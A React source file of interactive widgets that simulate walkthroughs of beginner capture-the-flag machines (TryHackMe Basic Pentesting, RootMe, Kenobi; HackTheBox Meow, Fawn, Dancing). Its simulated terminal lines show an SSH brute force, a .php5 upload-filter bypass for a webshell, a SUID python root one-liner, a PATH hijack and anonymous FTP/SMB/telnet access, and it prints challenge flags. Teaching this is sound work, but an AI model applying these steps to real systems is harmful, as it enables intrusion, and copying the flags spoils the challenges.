import React, { useState } from 'react';

export function BasicPentestingLab() {
  const [probedWeb, setProbedWeb] = useState(false);
  const [probedSmb, setProbedSmb] = useState(false);
  const [crackedSsh, setCrackedSsh] = useState(false);
  const [crackedKey, setCrackedKey] = useState(false);

  return (
    <div className="vuln-dm" role="region" aria-label="Basic Pentesting 3-Service Pivot Board">
      <div className="vuln-demo-top">
        <span className="vuln-demo-label">Interactive Pivot Board — Basic Pentesting (THM)</span>
        <button
          type="button"
          className="vuln-btn"
          onClick={() => {
            setProbedWeb(false);
            setProbedSmb(false);
            setCrackedSsh(false);
            setCrackedKey(false);
          }}
        >
          Reset target
        </button>
      </div>

      <div className="vuln-cards" style={{ marginBottom: '12px' }}>
        <div className="vuln-card">
          <h3>80/tcp · HTTP</h3>
          <p style={{ marginBottom: '10px' }}>Apache welcome page. Check if web is the entry point.</p>
          <button type="button" className="vuln-btn" onClick={() => setProbedWeb(true)}>
            {probedWeb ? 'Dead end (no vulns)' : 'Inspect website'}
          </button>
        </div>

        <div className="vuln-card">
          <h3>445/tcp · SMB</h3>
          <p style={{ marginBottom: '10px' }}>Anonymous share enumeration via enum4linux.</p>
          <button
            type="button"
            className="vuln-btn vuln-btn-accent"
            onClick={() => setProbedSmb(true)}
          >
            {probedSmb ? 'Leaked: jan, kay' : 'Enumerate SMB'}
          </button>
        </div>

        <div className="vuln-card">
          <h3>22/tcp · SSH</h3>
          <p style={{ marginBottom: '10px' }}>
            {probedSmb ? 'Usernames ready: brute-force jan & crack kay key.' : 'Locked — need valid usernames first.'}
          </p>
          {!crackedSsh ? (
            <button
              type="button"
              className="vuln-btn"
              disabled={!probedSmb}
              onClick={() => setCrackedSsh(true)}
            >
              Hydra jan@ssh
            </button>
          ) : (
            <button
              type="button"
              className="vuln-btn vuln-btn-accent"
              onClick={() => setCrackedKey(true)}
            >
              {crackedKey ? 'root shell (kay)' : 'ssh2john kay id_rsa'}
            </button>
          )}
        </div>
      </div>

      <div className="vuln-term" aria-live="polite">
        {!probedWeb && !probedSmb && <div className="vuln-t-dim">Probe a service card above to map the attack path.</div>}
        {probedWeb && <div className="y">[80/http] /development/ notes hint at SMB, but no direct web RCE.</div>}
        {probedSmb && <div className="g">[445/smb] enum4linux discovered Linux users: jan, kay</div>}
        {crackedSsh && <div className="y">[22/ssh] hydra found jan:armando → found /home/kay/.ssh/id_rsa</div>}
        {crackedKey && <div className="r">[privesc] john cracked id_rsa passphrase → kay sudo -l (ALL) → root</div>}
      </div>
    </div>
  );
}

export function RootmeLab() {
  const [selectedFile, setSelectedFile] = useState('shell.php');
  const [uploadedExt, setUploadedExt] = useState(null);
  const [suidRoot, setSuidRoot] = useState(false);

  const tryUpload = () => {
    if (selectedFile === 'shell.php') {
      setUploadedExt('blocked');
      setSuidRoot(false);
    } else {
      setUploadedExt('ok');
    }
  };

  return (
    <div className="vuln-dm" role="region" aria-label="RootMe Upload Filter and SUID Lab">
      <div className="vuln-demo-top">
        <span className="vuln-demo-label">Interactive Exploit — /panel Filter Bypass &amp; SUID Python</span>
        <span className="mono vuln-hint">Target: http://target/panel</span>
      </div>

      <div className="vuln-two">
        <div className="vuln-win">
          <header>1. Hidden /panel Upload Form</header>
          <div className="vuln-win-body">
            <div className="vuln-chips" style={{ marginBottom: 0 }}>
              {['shell.php', 'shell.php5'].map((fn) => (
                <button
                  key={fn}
                  type="button"
                  className={`vuln-chip-btn ${selectedFile === fn ? 'on' : ''}`}
                  onClick={() => setSelectedFile(fn)}
                >
                  {fn}
                </button>
              ))}
            </div>
            <button type="button" className="vuln-btn vuln-btn-accent" onClick={tryUpload}>
              Upload to /panel
            </button>
            {uploadedExt === 'blocked' && (
              <div className="vuln-verdict bad" style={{ marginTop: 0 }}>
                403 Rejected: &quot;.php&quot; extension is blacklisted!
              </div>
            )}
            {uploadedExt === 'ok' && (
              <div className="vuln-verdict ok" style={{ marginTop: 0 }}>
                200 OK: Saved at /uploads/shell.php5 (Apache executes .php5)
              </div>
            )}
          </div>
        </div>

        <div className="vuln-win">
          <header>2. Webshell → SUID Escalation</header>
          <div className="vuln-win-body">
            <div className="vuln-term vuln-term-compact">
              {uploadedExt !== 'ok'
                ? 'Waiting for executable webshell in /uploads/...'
                : suidRoot
                ? 'www-data$ python -c "import os; os.execl(\'/bin/sh\',\'sh\',\'-p\')"\n# id → uid=33(www-data) euid=0(root)\n# cat /root/root.txt → THM{pr1v3sc_d0n3}'
                : 'www-data@rootme:/var/www$ find / -perm -4000 2>/dev/null\n/usr/bin/python  ← SUID root!'}
            </div>
            <button
              type="button"
              className="vuln-btn"
              disabled={uploadedExt !== 'ok'}
              onClick={() => setSuidRoot(true)}
            >
              Run SUID python exploit
            </button>
          </div>
        </div>
      </div>
    </div>
  );
}

export function KenobiLab() {
  const [stage, setStage] = useState(0);

  const nodes = [
    { name: 'SMB :445', action: 'Read log.txt', detail: 'Leaked path: /home/kenobi/.ssh/id_rsa' },
    { name: 'ProFTPD :21', action: 'SITE CPFR/CPTO', detail: 'Copied id_rsa → /var/tmp/id_rsa (no login!)' },
    { name: 'NFS :2049', action: 'Mount /var/tmp', detail: 'ssh -i id_rsa kenobi@target → user shell' },
    { name: 'SUID menu', action: '$PATH hijack', detail: 'PATH=/tmp:$PATH /usr/bin/menu → root shell' }
  ];

  return (
    <div className="vuln-dm" role="region" aria-label="Kenobi Multi-Daemon Chain">
      <div className="vuln-demo-top">
        <span className="vuln-demo-label">Interactive Service Handoff — Kenobi (THM)</span>
        <button type="button" className="vuln-btn" onClick={() => setStage(0)}>
          Reset chain
        </button>
      </div>

      <div className="vuln-pipe">
        {nodes.map((n, idx) => {
          const unlocked = idx <= stage;
          return (
            <button
              key={n.name}
              type="button"
              className={`vuln-pipe-node ${unlocked ? 'on' : ''}`}
              onClick={() => setStage(idx)}
            >
              <span className="mono" style={{ fontSize: '12px', opacity: 0.8 }}>{n.name}</span>
              <strong>{n.action}</strong>
            </button>
          );
        })}
      </div>

      <div className="vuln-term" aria-live="polite" style={{ marginTop: '12px' }}>
        {nodes.slice(0, stage + 1).map((n, idx) => (
          <div key={n.name} className={idx === 3 ? 'r' : 'g'}>
            [{n.name}] {n.detail}
          </div>
        ))}
      </div>
    </div>
  );
}

export function MeowLab() {
  const [userInput, setUserInput] = useState('');
  const [loggedIn, setLoggedIn] = useState(false);
  const [flagRead, setFlagRead] = useState(false);
  const [msg, setMsg] = useState('Try logging in with a default username (admin, administrator, root).');

  const tryLogin = (u) => {
    setUserInput(u);
    if (u.trim().toLowerCase() === 'root') {
      setLoggedIn(true);
      setMsg('root@Meow:~#  (Passwordless root login succeeded!)');
    } else {
      setLoggedIn(false);
      setFlagRead(false);
      setMsg(`Password required for "${u || 'empty'}" — Login incorrect.`);
    }
  };

  return (
    <div className="vuln-dm" role="region" aria-label="HTB Meow Telnet Login Challenge">
      <div className="vuln-demo-top">
        <span className="vuln-demo-label">Interactive Login Challenge — HTB Meow (23/tcp Telnet)</span>
      </div>

      <div className="vuln-row">
        <input
          type="text"
          aria-label="Telnet username"
          placeholder="Enter username..."
          value={userInput}
          onChange={(e) => setUserInput(e.target.value)}
        />
        <button type="button" className="vuln-btn vuln-btn-accent" onClick={() => tryLogin(userInput)}>
          Connect
        </button>
        {['admin', 'administrator', 'root'].map((u) => (
          <button key={u} type="button" className="vuln-preset" onClick={() => tryLogin(u)}>
            {u}
          </button>
        ))}
      </div>

      <div className="vuln-term" aria-live="polite">
        <div>$ telnet 10.129.1.17 23</div>
        <div className={loggedIn ? 'g' : 'y'}>{msg}</div>
        {flagRead && <div className="g">root@Meow:~# cat flag.txt → b40abdfe23665f766f9c61ecba8a4c19</div>}
      </div>

      {loggedIn && !flagRead && (
        <div className="vuln-row" style={{ marginTop: '10px', marginBottom: 0 }}>
          <button type="button" className="vuln-btn vuln-btn-accent" onClick={() => setFlagRead(true)}>
            ls &amp;&amp; cat flag.txt
          </button>
        </div>
      )}
    </div>
  );
}

export function FawnLab() {
  const [authed, setAuthed] = useState(false);
  const [downloaded, setDownloaded] = useState(false);
  const [readFlag, setReadFlag] = useState(false);

  return (
    <div className="vuln-dm" role="region" aria-label="HTB Fawn Dual-Pane FTP Client">
      <div className="vuln-demo-top">
        <span className="vuln-demo-label">Interactive File Transfer — HTB Fawn (21/tcp vsftpd 3.0.3)</span>
        <button
          type="button"
          className="vuln-btn"
          onClick={() => {
            setAuthed(false);
            setDownloaded(false);
            setReadFlag(false);
          }}
        >
          Disconnect
        </button>
      </div>

      <div className="vuln-two">
        <div className="vuln-win">
          <header>Remote FTP Server (10.129.1.14:21)</header>
          <div className="vuln-win-body">
            {!authed ? (
              <button type="button" className="vuln-btn vuln-btn-accent" onClick={() => setAuthed(true)}>
                Login as &quot;anonymous&quot;
              </button>
            ) : (
              <>
                <div className="mono" style={{ fontSize: '13px' }}>230 Login successful. /pub/</div>
                <button
                  type="button"
                  className="vuln-btn vuln-btn-accent"
                  disabled={downloaded}
                  onClick={() => setDownloaded(true)}
                >
                  {downloaded ? '✓ flag.txt downloaded' : 'ftp> get flag.txt'}
                </button>
              </>
            )}
          </div>
        </div>

        <div className="vuln-win">
          <header>Local Machine (~/fawn)</header>
          <div className="vuln-win-body">
            {!downloaded ? (
              <div className="vuln-hint">Empty directory. FTP cannot `cat` remote files without `get` first.</div>
            ) : (
              <>
                <div className="mono" style={{ fontSize: '13px' }}>-rw-r--r-- flag.txt (32 bytes)</div>
                <button type="button" className="vuln-btn" onClick={() => setReadFlag(true)}>
                  cat flag.txt
                </button>
                {readFlag && (
                  <div className="vuln-verdict ok" style={{ marginTop: 0 }}>
                    035db21c881520061c53e0536e44f815
                  </div>
                )}
              </>
            )}
          </div>
        </div>
      </div>
    </div>
  );
}

export function DancingLab() {
  const [selectedShare, setSelectedShare] = useState(null);
  const [folder, setFolder] = useState(null);

  return (
    <div className="vuln-dm" role="region" aria-label="HTB Dancing SMB Share Browser">
      <div className="vuln-demo-top">
        <span className="vuln-demo-label">Interactive SMB Share Browser — HTB Dancing (445/tcp)</span>
        <span className="mono vuln-hint">smbclient -L //target -N</span>
      </div>

      <div className="vuln-chips">
        {[
          { name: 'ADMIN$', open: false },
          { name: 'IPC$', open: false },
          { name: 'WorkShares', open: true }
        ].map((sh) => (
          <button
            key={sh.name}
            type="button"
            className={`vuln-chip-btn ${selectedShare === sh.name ? 'on' : ''}`}
            onClick={() => {
              setSelectedShare(sh.name);
              setFolder(null);
            }}
          >
            {sh.open ? '🔓 ' : '🔒 '}
            {sh.name}
          </button>
        ))}
      </div>

      {selectedShare === 'WorkShares' && (
        <div className="vuln-row">
          <button
            type="button"
            className={`vuln-btn ${folder === 'Amy.J' ? 'vuln-btn-accent' : ''}`}
            onClick={() => setFolder('Amy.J')}
          >
            📁 Amy.J/
          </button>
          <button
            type="button"
            className={`vuln-btn ${folder === 'James.P' ? 'vuln-btn-accent' : ''}`}
            onClick={() => setFolder('James.P')}
          >
            📁 James.P/
          </button>
        </div>
      )}

      <div className="vuln-term" aria-live="polite">
        {!selectedShare && <div className="vuln-t-dim">Click an SMB share above to test null-session (-N) access.</div>}
        {(selectedShare === 'ADMIN$' || selectedShare === 'IPC$') && (
          <div className="r">tree connect failed: NT_STATUS_ACCESS_DENIED</div>
        )}
        {selectedShare === 'WorkShares' && !folder && (
          <div className="g">smb: \&gt; dir → Amy.J/   James.P/  (pick a folder)</div>
        )}
        {folder === 'Amy.J' && <div className="y">smb: \Amy.J\&gt; worknotes.txt (internal schedule)</div>}
        {folder === 'James.P' && (
          <div className="g">smb: \James.P\&gt; get flag.txt → 5f61c10dffbc77a70405ed81e717dc22</div>
        )}
      </div>
    </div>
  );
}
